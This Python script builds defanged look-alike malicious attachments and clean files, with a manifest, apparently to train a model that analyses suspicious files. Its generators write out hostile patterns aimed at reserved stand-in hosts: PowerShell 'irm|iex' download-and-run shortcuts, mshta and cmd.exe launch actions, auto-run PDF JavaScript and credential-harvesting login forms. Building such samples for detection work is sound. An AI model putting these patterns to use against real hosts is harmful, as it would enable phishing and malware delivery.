#!/usr/bin/env python3
"""Harmless look-alike attachments for training the `inspect_suspicious` file analysis.

Each sample carries the same static warning signs real malicious attachments do (auto-run PDF
actions and JavaScript, shortcuts that launch PowerShell, double extensions, password-protected
archives hiding scripts, HTML credential forms, HTA/SVG with scripts), but does nothing harmful:
every URL is under the reserved .example / .invalid names (RFC 2606), scripts only show a message
or point at those names, and the "executables" are a DOS stub that just prints a line. Clean
files (plain PDF, text, images, archives of documents) are made too, so the model also sees what
normal looks like.

  envs/train/bin/python scripts/build_lab_samples.py --out data/lab_samples --n 40
Writes <out>/<id>/<filename> plus <out>/manifest.jsonl (id, filename, kind, malicious-looking or
clean, which signs it carries). Never published (data/ isn't on the publish allow-list).
"""
import argparse
import io
import json
import random
import struct
import subprocess
import zipfile
from pathlib import Path

LURES = ["Invoice", "Payment_Advice", "Remittance", "Purchase_Order", "Shipping_Notice", "DHL_AWB",
         "Scan", "Statement", "Payroll_Update", "Voicemail", "Contract", "RFQ", "Tax_Form",
         "Bank_Details", "Order_Confirmation", "Document", "Fax", "Benefits_2026", "HR_Policy"]
BENIGN = ["meeting_notes", "agenda", "report_q3", "photo", "readme", "minutes", "schedule",
          "budget_draft", "trip_itinerary", "manual"]
HOSTS = ["login-verify.example", "secure-docs.example", "cdn-update.invalid", "files-share.example",
         "auth-portal.invalid", "invoice-view.example", "dl.payload.invalid"]


def pdf(objs):
    """Minimal valid PDF from a list of object bodies (1-based ids)."""
    out = io.BytesIO()
    out.write(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
    offs = []
    for i, body in enumerate(objs, 1):
        offs.append(out.tell())
        out.write(f"{i} 0 obj\n".encode() + body.encode() + b"\nendobj\n")
    x = out.tell()
    out.write(f"xref\n0 {len(objs) + 1}\n0000000000 65535 f \n".encode())
    for o in offs:
        out.write(f"{o:010d} 00000 n \n".encode())
    out.write(f"trailer\n<< /Size {len(objs) + 1} /Root 1 0 R >>\nstartxref\n{x}\n%%EOF\n".encode())
    return out.getvalue()


def pdf_page(text, extra_catalog="", extra_objs=(), annots=""):
    stream = f"BT /F1 14 Tf 72 720 Td ({text}) Tj ET"
    objs = [f"<< /Type /Catalog /Pages 2 0 R {extra_catalog} >>",
            "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            f"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R "
            f"/Resources << /Font << /F1 5 0 R >> >> {annots} >>",
            f"<< /Length {len(stream)} >>\nstream\n{stream}\nendstream",
            "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>"]
    return pdf(objs + list(extra_objs))


def lnk(target, args, icon=None):
    """Minimal Windows shell link (MS-SHLLINK) with relative path, arguments and icon location."""
    flags = 0x08 | 0x20 | 0x80  # HasRelativePath | HasArguments | IsUnicode
    if icon:
        flags |= 0x40
    hdr = struct.pack("<I16sIIQQQIIIHHII", 0x4C, bytes.fromhex("0114020000000000c000000000000046"),
                      flags, 0x20, 0, 0, 0, 0, 0, 7, 0, 0, 0, 0)

    def s(x):
        return struct.pack("<H", len(x)) + x.encode("utf-16-le")
    return hdr + s(target) + s(args) + (s(icon) if icon else b"")


DOS_STUB = (b"MZ" + b"\x00" * 58 + struct.pack("<I", 0) +  # e_lfanew 0: DOS program, not PE
            b"\x0e\x1f\xba\x0e\x00\xb4\x09\xcd\x21\xb8\x01\x4c\xcd\x21This sample does nothing.\r\n$")


def zbytes(files, password=None, tmp=None):
    files = [(n, b.encode() if isinstance(b, str) else b) for n, b in files]
    if password:  # zipfile can't encrypt; use 7z
        d = Path(tmp)
        d.mkdir(parents=True, exist_ok=True)
        for n, b in files:
            (d / n).write_bytes(b)
        out = d / "a.zip"
        subprocess.run(["7z", "a", "-tzip", f"-p{password}", "a.zip"] + [n for n, _ in files],
                       check=True, capture_output=True, cwd=d)
        return out.read_bytes()
    bio = io.BytesIO()
    with zipfile.ZipFile(bio, "w", zipfile.ZIP_DEFLATED) as z:
        for n, b in files:
            z.writestr(n, b)
    return bio.getvalue()


def make(rng, i, tmp):
    lure, host = rng.choice(LURES), rng.choice(HOSTS)
    num = rng.randint(1000, 99999)
    url = f"https://{host}/{rng.choice(['view', 'doc', 'id', 's'])}/{num}"
    k = rng.randrange(10) if rng.random() < 0.6 else 10 + rng.randrange(4)  # ~40% clean
    if k == 0:
        js = f"app.alert('Loading secure document...'); this.submitForm('{url}');"
        b = pdf_page(f"{lure} {num}", "/OpenAction 6 0 R", [f"<< /S /JavaScript /JS ({js}) >>"])
        return f"{lure}_{num}.pdf", b, "pdf", True, ["auto-run JavaScript on open"]
    if k == 1:
        b = pdf_page(f"Click to view {lure}", "", [f"<< /Type /Annot /Subtype /Link /Rect [72 600 400 640] "
                     f"/A << /S /URI /URI ({url}) >> >>"], annots="/Annots [6 0 R]")
        return f"{lure}_{num}.pdf", b, "pdf", True, ["only content is a link to an external site"]
    if k == 2:
        b = pdf_page(f"{lure}", "/OpenAction << /S /Launch /F (cmd.exe) /Win << /F (cmd.exe) "
                     f"/P (/c start {url}) >> >>")
        return f"{lure}_{num}.pdf", b, "pdf", True, ["Launch action runs a program"]
    if k == 3:
        args = rng.choice([f"-w hidden -nop -c \"iwr {url} -OutFile $env:TEMP\\u.txt\"",
                           f"-ep bypass -w hidden -c \"irm {url}|iex\""])
        b = lnk(r"..\..\..\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", args,
                r"C:\Windows\System32\shell32.dll")
        return f"{lure}_{num}.pdf.lnk", b, "lnk", True, ["shortcut runs hidden PowerShell", "fake .pdf name"]
    if k == 4:
        b = DOS_STUB
        ext = rng.choice(["pdf.exe", "docx.exe", "jpg.scr"])
        return f"{lure}_{num}.{ext}", b, "exe", True, ["double extension", "executable"]
    if k == 5:
        inner = [(f"{lure}_{num}.js", f"WScript.Echo('sample'); // would fetch {url}".encode())]
        b = zbytes(inner, password=str(rng.randint(1000, 9999)), tmp=f"{tmp}/z{i}")
        return f"{lure}_{num}.zip", b, "zip", True, ["password-protected", "contains a script"]
    if k == 6:
        h = (f"<html><head><title>{rng.choice(['Microsoft 365', 'Outlook', 'DocuSign', 'Adobe Document Cloud'])}"
             f"</title></head><body><h3>Sign in to view {lure.replace('_', ' ')}</h3>"
             f"<form action='{url}' method='post'><input name='email'><input type='password' name='pass'>"
             f"<button>View document</button></form></body></html>")
        return f"{lure}_{num}.html", h.encode(), "html", True, ["credential form posting elsewhere"]
    if k == 7:
        h = (f"<html><head><HTA:APPLICATION showintaskbar='no' windowstate='minimize'/>"
             f"<script language='VBScript'>MsgBox \"sample\" ' would run: mshta {url}</script></head></html>")
        return f"{lure}_{num}.hta", h.encode(), "hta", True, ["HTA runs scripts with full user rights"]
    if k == 8:
        s = (f"<svg xmlns='http://www.w3.org/2000/svg' width='400' height='100'><text x='10' y='50'>"
             f"{lure}</text><script>window.location='{url}'</script></svg>")
        return f"{lure}_{num}.svg", s.encode(), "svg", True, ["image with a script that redirects"]
    if k == 9:
        inner = [(f"{lure}_{num}.pdf.lnk", lnk(r"..\..\Windows\System32\cmd.exe",
                                               f"/c start /min mshta {url}"))]
        return f"{lure}_{num}.zip", zbytes(inner), "zip", True, ["archive hides a shortcut", "fake .pdf name"]
    # clean
    name = rng.choice(BENIGN)
    if k == 10:
        return f"{name}.pdf", pdf_page(f"{name.replace('_', ' ')} - page 1"), "pdf", False, []
    if k == 11:
        return f"{name}.txt", f"{name}\n\nNothing unusual here.\n".encode(), "txt", False, []
    if k == 12:
        doc = zbytes([("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/'
                       'package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/>'
                       '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-'
                       'officedocument.wordprocessingml.document.main+xml"/></Types>'),
                      ("word/document.xml", '<?xml version="1.0"?><w:document xmlns:w="http://schemas.'
                       'openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>'
                       f'{name}</w:t></w:r></w:p></w:body></w:document>')])
        return f"{name}.docx", doc, "docx", False, []
    inner = [(f"{name}.pdf", pdf_page(name)), (f"{name}_notes.txt", b"notes\n")]
    return f"{name}.zip", zbytes(inner), "zip", False, []


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", default="data/lab_samples")
    ap.add_argument("--n", type=int, default=39)
    ap.add_argument("--seed", type=int, default=7)
    a = ap.parse_args()
    out = Path(a.out)
    out.mkdir(parents=True, exist_ok=True)
    rng = random.Random(a.seed)
    with (out / "manifest.jsonl").open("w") as man:
        for i in range(a.n):
            fn, b, kind, bad, signs = make(rng, i, str(out / ".tmp"))
            d = out / f"s{i:04d}"
            d.mkdir(exist_ok=True)
            (d / fn).write_bytes(b)
            man.write(json.dumps({"id": f"s{i:04d}", "file": f"s{i:04d}/{fn}", "kind": kind,
                                  "looks_malicious": bad, "signs": signs}) + "\n")
    subprocess.run(["rm", "-rf", str(out / ".tmp")])
    print(f"wrote {a.n} samples to {out}")


if __name__ == "__main__":
    main()
